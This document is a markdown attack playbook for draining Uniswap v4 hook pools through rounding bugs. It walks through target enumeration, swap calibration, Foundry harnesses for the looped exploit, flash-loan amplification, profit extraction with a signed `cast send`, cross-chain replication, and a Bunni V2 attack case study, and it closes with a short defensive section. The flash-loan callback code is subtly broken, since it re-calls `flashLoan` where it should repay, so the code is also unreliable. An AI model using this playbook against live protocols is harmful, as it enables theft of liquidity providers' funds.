# DeFi/AMM Exploitation: Uniswap v4 Hook Precision & Rounding Abuse

## Attack Model & Preconditions

**When to use:** Any Uniswap v4–style pool whose `PoolKey.hooks` is non-zero and whose hook performs extra accounting on every swap or liquidity event (LDF/rebalancer, step redistributions, range activation, per-caller credit ledgers).

**Preconditions to validate before running anything:**

| Requirement | Evidence needed | Failure mode if absent |
|---|---|---|
| v4-style `PoolManager` with hook callbacks | `PoolKey.hooks != address(0)` | No custom accounting to attack |
| Hook returns custom deltas | `beforeSwap`/`afterSwap` return `bytes`/`BalanceDelta` | Rounding residue is not credited to caller |
| Rounding biased toward swap initiator | `mulDiv` floor vs `mulDivUp` asymmetry between forward calc and settlement | Zero-sum; no profit |
| Caller can withdraw accumulated credit | Hook withdrawal/settlement path callable by `msg.sender` | Credit accrues but cannot be realized |
| Atomic multi-swap execution | Flash loan (Aave V3) or bundled tx | Gas/amortization kills marginal gain |

**Attack flow:** calibrate an exact-input swap that lands just across a hook threshold → exploit the rounding branch → repeat N times → withdraw inflated credit → repay flash loan.

## Pool & Hook Enumeration

**When to use:** Recon phase — build the candidate list before touching math.

1. Enumerate every v4 pool reachable through the factory/quoter. Record `currency0`, `currency1`, `fee`, `tickSpacing`, `hooks`.
2. Filter to `hooks != address(0)`. Cross-check against the deployed-hook registry and the pool's `PoolManager` address (a hook bound to one manager cannot be used with another).
3. Dump the hook ABI and bytecode. Look for callback selectors: `beforeInitialize`, `afterInitialize`, `beforeAddLiquidity`, `afterAddLiquidity`, `beforeRemoveLiquidity`, `afterRemoveLiquidity`, `beforeSwap`, `afterSwap`, `beforeDonate`, `afterDonate`.
4. Flag any non-standard public/external functions on the hook: rebalance, redistribute, compound, accrue, sync, withdraw, redeem, claim.
5. Grep the source for the math primitives that matter: `mulDiv`, `mulDivUp`, `div`, `/` on liquidity-derived values, `sqrtPriceX96` ↔ amount conversions, `tickSpacing` rounding, `SafeCast.toUint256`, `int256`↔`uint256` casts.

```bash
# ABI + selectors
cast interface <HOOK_ADDR> > hook.abi.json
jq -r '.[] | select(.type=="function") | "\(.name)(\(.inputs|map(.type)|join(",")))"' hook.abi.json | sort

# locate rounding-sensitive call sites in verified source
rg -n 'mulDiv|mulDivUp|SqrtPriceMath|TickMath|SafeCast|toUint256|tickSpacing' src/hook/
```

## Hook Math & Threshold Modeling

**When to use:** After a candidate hook is confirmed; this is the step that decides whether the bug is real.

1. Reconstruct the hook's liquidity/redistribution formula from state reads: `sqrtPriceX96`, `tickLower`, `tickUpper`, `currentTick`, `fee`, net liquidity, bucket/boundary arrays.
2. Enumerate every threshold the hook branches on: tick boundaries, bucket edges, LDF breakpoints, min-swap-size rebalance triggers.
3. For each branch, write down the rounding mode of the forward computation **and** of the settlement path. They must match; any asymmetry is the bug.
4. Identify where values are cast between `int256` and `uint256`, where `mulDiv` floors implicitly, and where a tick is used raw in one path but tick-spaced in another.
5. Record the sign convention of the delta: which direction credits `msg.sender` and which debits the pool.
6. Write down the invariant the hook claims to preserve (value conservation modulo fees, or a liquidity-density identity) so you can later assert it.

```bash
# snapshot the state inputs the formula depends on
cast call <POOL_MANAGER> "slot0((address,address,uint24,int24,address))" \
  $(cast abi-encode "f(address,address,uint24,int24,address)" $C0 $C1 $FEE $TS $HOOK) \
  --rpc-url $RPC

cast call <POOL_MANAGER> "getLiquidity((address,address,uint24,int24,address))" \
  $(cast abi-encode "f(address,address,uint24,int24,address)" $C0 $C1 $FEE $TS $HOOK) \
  --rpc-url $RPC
```

## Tick & SqrtPrice Boundary Calibration

**When to use:** You need the exact `Δin` that crosses a threshold and lands on the favorable rounding branch.

1. Pick the target boundary tick `t_b` and the pool's current tick `t_c`. Compute the real-value next price with `sqrtP_next = sqrtP_current × 1.0001^(Δtick)`, then convert to Q64.96 the same way core `TickMath` does (core rounding, not your own).
2. For a zero-for-one (token0 in) exact-input swap, estimate required input with the Q64.96-aware form: `Δx ≈ L × |ΔsqrtP| × 2^96 / (sqrtP_next × sqrtP_current)`. Match the core routine's direction-specific rounding exactly.
3. Start from that estimate and sweep `Δin` by ±1 wei around it. For each candidate, simulate the swap and read the resulting hook delta.
4. Keep the candidate whose post-swap hook settlement credits the caller more than the swap cost, leaving a positive residual delta or credit in the hook's ledger.
5. Verify the swap itself does not revert: `sqrtPriceLimitX96` must be strictly inside the valid range and must not equal the zero price limit (a zero limit reverts), and `amountSpecified` must be negative for exact input.
6. Record the winning `Δin` and the tick it lands on; this is the unit of repetition.

```bash
# inspect a single candidate swap on a fork
cast call <POOL_MANAGER> "swap((address,address,uint24,int24,address),bool,int256,uint160,bytes)" \
  $(cast abi-encode "f((address,address,uint24,int24,address),bool,int256,uint160,bytes)" "$KEY" false $NEG_AMT $SPL $DATA) \
  --rpc-url $RPC --trace
```

## Foundry Harness: Threshold-Crossing Swap Loop

**When to use:** You need a reproducible proof that one iteration pays for itself, before scaling to a loop.

1. Create a fork of the target chain with the pool already initialized (fork at a block where the hook's state is the vulnerable state).
2. Initialize a test pool with the target `PoolKey` and `initialSqrtPriceX96` matching the live pool.
3. Implement `calibrateToCrossThreshold(key, targetTickBoundary)` to return the `Δin` found in the calibration step.
4. Run the swap loop inside `PoolManager.unlockCallback` — a v4 swap reverts outside an unlock.
5. Assert, per iteration, that the hook's credited delta exceeds the token amount paid in; log `credited - paid` to confirm positive carry per swap.
6. Assert the accumulated credit is withdrawable and that the withdrawal net of costs is positive.

```solidity
function test_precision_rounding_abuse() public {
    // 1) Arrange: set up pool with hook
    PoolKey memory key = PoolKey({
        currency0: USDC,
        currency1: USDT,
        fee: 500, // 0.05%
        tickSpacing: 10,
        hooks: IHooks(address(bunniHook))
    });
    pm.initialize(key, initialSqrtPriceX96);

    // 2) Determine a boundary-crossing exactInput
    uint256 exactIn = calibrateToCrossThreshold(key, targetTickBoundary);

    // 3) Loop swaps to accrue rounding credit (must run inside PoolManager unlockCallback)
    for (uint i; i < iterations; i++) {
        pm.unlock(
            abi.encode(key, true, exactIn, MIN_SQRT_PRICE, "")
        );
    }

    // 4) Realize the credit through the hook's withdrawal path
    uint256 before = token0.balanceOf(address(this));
    bunniHook.withdraw(...);
    assertGt(token0.balanceOf(address(this)) - before, 0);
}
```

## Foundry Harness: Flash-Loan Amplification

**When to use:** Marginal per-swap gain is real but gas makes it unprofitable alone — bundle iterations with borrowed float.

1. Choose notional large enough that gas amortization is irrelevant (historical scale: ~3M USDT or ~2000 WETH).
2. Implement `executeOperation` on an Aave V3-compatible callback contract: it receives `assets`, `amounts`, `premiums`, `initiator`, `params`.
3. Inside the callback, run the calibrated swap loop, then withdraw the accrued credit.
4. Repay principal plus premium before returning `true`.
5. Repay in the same transaction; a revert on repayment loses the flash-loan fee only, not principal, so the loop must be net-positive before you return.

```solidity
function executeOperation(
    address[] calldata assets,
    uint256[] calldata amounts,
    uint256[] calldata premiums,
    address initiator,
    bytes calldata params
) external returns (bool) {
    // run threshold-crossing swap loop here
    for (uint i; i < iterations; i++) {
        pm.unlock(abi.encode(key, true, exactIn, MIN_SQRT_PRICE, ""));
    }
    bunniHook.withdraw(...);
    // repay principal + premium
    for (uint i; i < assets.length; i++) {
        IERC20(assets[i]).approve(address(pool), amounts[i] + premiums[i]);
    }
    POOL.flashLoan(assets, amounts, abi.encode(exactIn, iterations));
    return true;
}
```

## Custom Accounting & Delta Re-Computation Abuse

**When to use:** The hook tracks per-caller credits or recomputes deltas on state that has not yet settled.

1. Trace how the hook produces `BalanceDelta` / `HookDelta` and how the manager settles it. Identify whether residue is stored as a credit balance or settled immediately.
2. Check whether a withdrawal path exists that the caller can invoke, and whether it recomputes the delta against pre-swap state.
3. Test the alternating sequence inside a single unlock: swap → withdraw → swap → withdraw. If the hook recomputes on a state that was never settled, the deltas diverge.
4. Measure divergence: compare the hook's internal credit after N alternations against the naive expectation. Non-zero drift that favors the caller is the exploitable condition.
5. Confirm the unlock settlement at the end does not claw back the difference; if it does, the alternation gain nets to zero.

```bash
# dump hook credit accounting around a swap+withdraw pair
cast call <HOOK_ADDR> "credits(address)" $ATTACKER --rpc-url $RPC
cast call <HOOK_ADDR> "withdraw(uint256)" 0 --rpc-url $RPC --trace
```

## Exit Strategy & Profit Realization

**When to use:** After the loop is proven net-positive.

1. Withdraw the accrued credit from the hook in the same transaction as the loop, before the unlock settles.
2. Swap any residual hook token balance back to a quote asset at a price above your entry cost; choose the route with the shallowest impact for the size.
3. Repay the flash loan plus premium from the withdrawn proceeds; the remainder is profit.
4. Track per-iteration gas cost against per-iteration credit to compute the break-even iteration count, then set `iterations` above it with margin.
5. Do not leave the hook credit on the contract — a later state change may make it unclaimable.

```bash
cast send <HOOK_ADDR> "withdraw(uint256)" $AMOUNT --private-key $PK --rpc-url $RPC
```

## Cross-Chain Replication

**When to use:** The same hook code is deployed on multiple chains, or you need to pick the chain with the thinnest liquidity and cheapest flash-loan terms.

1. Enumerate per-chain deployments of the hook and the pools using it. Confirm bytecode hash equality before assuming the same math.
2. Recalibrate the boundary `Δin` per chain — liquidity, tick spacing, and starting price differ, so the threshold offset differs.
3. Source flash-loan liquidity per chain; borrow depth and bridge routes differ and constrain notional.
4. Prefer the chain where the flash-loan notional is largest relative to pool depth, then confirm the withdrawal path is unlocked on that chain.
5. Model the whole operation as a single atomic transaction per chain; multi-chain exits introduce fill and bridge risk that usually exceeds the gain.

```bash
for rpc in $RPC_ETH $RPC_UNICHAIN $RPC_ARB; do
  echo "== $rpc"
  cast call <POOL_MANAGER> "getSlot0((address,address,uint24,int24,address))" \
    $(cast abi-encode "f(address,address,uint24,int24,address)" $C0 $C1 $FEE $TS $HOOK) \
    --rpc-url $rpc
done
```

## Root-Cause Taxonomy for Hook Math

**When to use:** Triage a suspected hook bug; match the symptom to a defect class.

| Defect class | Observable symptom | Where to look |
|---|---|---|
| Mixed rounding semantics | `mulDiv` floors while settlement effectively rounds up | forward calc vs. settlement path |
| Token↔liquidity conversion asymmetry | Same conversion yields different liquidity in each direction | density/LDF conversion helpers |
| Tick alignment error | Boundary behavior differs by ±1 tick depending on the path | raw tick vs tick-spaced tick |
| `int256`↔`uint256` sign/overflow | Delta flips direction or wraps at large values | settlement casts |
| Q64.96 precision loss | Small balances round to zero or overshoot | `sqrtPriceX96` ↔ amount mapping |
| Residue tracked as caller credit | Per-swap remainder accumulates and is withdrawable | internal ledger vs burn/treasury sink |

## Case Study: Bunni V2 (2025-09-02)

**When to use:** Reference pattern for a multi-stage attack where micro-rounding precedes a large sandwich — useful when your hook's rounding is only exploitable after liquidity is distorted.

**Target facts:** Bunni V2 — a Uniswap v4 hook using a Liquidity Density Function to compute token density and total-liquidity estimates. Affected pools: USDC/USDT on Ethereum and weETH/ETH on Unichain, ~$8.4M total.

**Stage 1 — price push.**
1. Flash-borrow ~3M USDT.
2. Swap to push the tick to ~5000, shrinking the active USDC balance to ~28 wei.

**Stage 2 — rounding drain.**
3. Perform 44 tiny withdrawals.
4. Exploit floor rounding in `BunniHubLogic::withdraw()` to reduce the active USDC balance from 28 wei to 4 wei (−85.7%) while burning only a tiny fraction of LP shares.
5. Observe total liquidity drop of ~84.4% — the micro-withdrawals ratchet the pool's active balance downward.

**Stage 3 — liquidity rebound sandwich.**
6. Move the tick to ~839,189 (1 USDC ≈ 2.77e36 USDT) with a large swap.
7. Liquidity estimates flip and increase by ~16.8%.
8. Swap back at the inflated price and exit with profit; repay the flash loan.

**The defective line and the upstream fix.**

```solidity
// BunniHubLogic::withdraw() idle balance update (simplified)
uint256 newBalance = balance - balance.mulDiv(shares, currentTotalSupply);
// Fix: round up to avoid cumulative underestimation
uint256 newBalance = balance - balance.mulDivUp(shares, currentTotalSupply);
```

## Hunting Checklist

**When to use:** Pre-commit review before signing any transaction or publishing a finding.

| # | Question | Pass condition |
|---|---|---|
| 1 | Is `PoolKey.hooks` non-zero, and which callbacks are enabled? | Known callback set enumerated |
| 2 | Does the hook run custom per-swap redistribution/rebalance math? | Tick/threshold logic documented |
| 3 | Where are `div`/`mulDiv`, Q64.96 conversions, and `SafeCast` used? | Rounding mode stated at each site |
| 4 | Can `Δin` barely cross a boundary and land on the favorable branch? | Demonstrated for both directions, exactInput and exactOutput |
| 5 | Is residue tracked per caller and withdrawable? | Neutralized or sink-bound |
| 6 | Do forward and settlement paths agree at ±1 wei? | Identical or always-round-against-user |
| 7 | Does the hook's credit survive the manager's final settlement? | No cl clawback of the drift |

## Defensive Guidance

**When to use:** Writing the remediation or reviewing a hook fix.

1. Differential-test the hook math against a high-precision rational reference; require equality or a bounded error that is always adversarial to the caller.
2. Property-test conservation: the sum of token deltas and liquidity deltas across every swap path plus hook adjustments must conserve value modulo fees.
3. Assert no path creates a positive net credit for the swap initiator across repeated exact-input iterations.
4. Add boundary tests at ±1 wei around every tick/threshold for both `exactInput` and `exactOutput`.
5. Centralize rounding in helpers that always round against the user; remove implicit floors and mixed casts.
6. Route unavoidable residue to a treasury sink or burn it — never attribute it to `msg.sender`.
7. Add guardrails: minimum swap size for rebalance triggers, disable rebalances when deltas are sub-wei, sanity-check deltas against expected ranges.
8. Review `beforeSwap`/`afterSwap` and the before/after liquidity callbacks together — they must agree on tick alignment and delta rounding.
9. Guard withdrawal paths: recompute credits only from settled state, and cap per-block withdrawals.
